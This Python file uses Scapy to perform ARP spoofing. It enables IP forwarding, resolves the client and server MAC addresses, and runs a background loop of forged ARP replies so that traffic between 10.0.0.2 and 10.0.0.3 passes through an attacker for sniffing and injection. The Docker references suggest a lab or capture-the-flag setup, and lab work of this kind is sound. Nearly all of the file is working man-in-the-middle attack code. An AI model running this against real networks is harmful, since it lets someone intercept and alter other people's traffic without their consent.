#!/usr/bin/env python3
"""
ARP Spoofing Helper — Man-in-the-Middle Setup
==============================================
Performs ARP spoofing to redirect traffic between client and server
through the attacker. This is required because Docker bridge networking
only delivers packets to the correct destination container.

By spoofing ARP, the attacker tells:
  - The client: "I am the server" (attacker's MAC for server's IP)
  - The server: "I am the client" (attacker's MAC for client's IP)

With IP forwarding enabled, traffic still flows but passes through
the attacker, allowing sniffing and injection.
"""

import threading
import time
import sys
from scapy.all import ARP, Ether, send, sendp, srp, conf

conf.verb = 0

CLIENT_IP = "10.0.0.3"
SERVER_IP = "10.0.0.2"


def get_mac(ip):
    """Resolve IP to MAC address using ARP request."""
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip), timeout=5, verbose=0)
    if ans:
        return ans[0][1].hwsrc
    return None


def enable_ip_forwarding():
    """Enable IP forwarding so traffic flows through the attacker."""
    try:
        with open('/proc/sys/net/ipv4/ip_forward', 'w') as f:
            f.write('1')
        return True
    except Exception as e:
        print(f"[!] Could not enable IP forwarding: {e}")
        return False


def arp_spoof(target_ip, spoof_ip, target_mac):
    """Send a single spoofed ARP reply to target using layer 2."""
    packet = Ether(dst=target_mac) / ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    sendp(packet, verbose=0)


def restore_arp(target_ip, gateway_ip, target_mac, gateway_mac):
    """Restore original ARP entries (cleanup)."""
    packet = Ether(dst=target_mac) / ARP(op=2, pdst=target_ip, hwdst=target_mac,
                                          psrc=gateway_ip, hwsrc=gateway_mac)
    sendp(packet, count=4, verbose=0)


def start_arp_spoofing(client_ip=CLIENT_IP, server_ip=SERVER_IP):
    """
    Start ARP spoofing in a background thread.
    Returns True if successful, False otherwise.
    """
    print("[*] Setting up Man-in-the-Middle (ARP Spoofing)...")

    # Enable IP forwarding
    if not enable_ip_forwarding():
        print("[!] WARNING: IP forwarding failed. Traffic may not flow.")

    # Resolve MAC addresses
    print(f"[*] Resolving MAC addresses...")
    client_mac = get_mac(client_ip)
    server_mac = get_mac(server_ip)

    if not client_mac:
        print(f"[!] Could not resolve MAC for client ({client_ip})")
        return False
    if not server_mac:
        print(f"[!] Could not resolve MAC for server ({server_ip})")
        return False

    print(f"[*] Client: {client_ip} → {client_mac}")
    print(f"[*] Server: {server_ip} → {server_mac}")
    print(f"[*] IP forwarding: enabled")

    def spoof_loop():
        """Continuously send spoofed ARP replies."""
        while True:
            try:
                # Tell client: "I am the server"
                arp_spoof(client_ip, server_ip, client_mac)
                # Tell server: "I am the client"
                arp_spoof(server_ip, client_ip, server_mac)
                time.sleep(1)
            except Exception:
                pass

    thread = threading.Thread(target=spoof_loop, daemon=True)
    thread.start()

    # Give ARP tables time to update
    time.sleep(2)

    print(f"[✓] ARP spoofing ACTIVE — all traffic now flows through attacker\n")
    return True
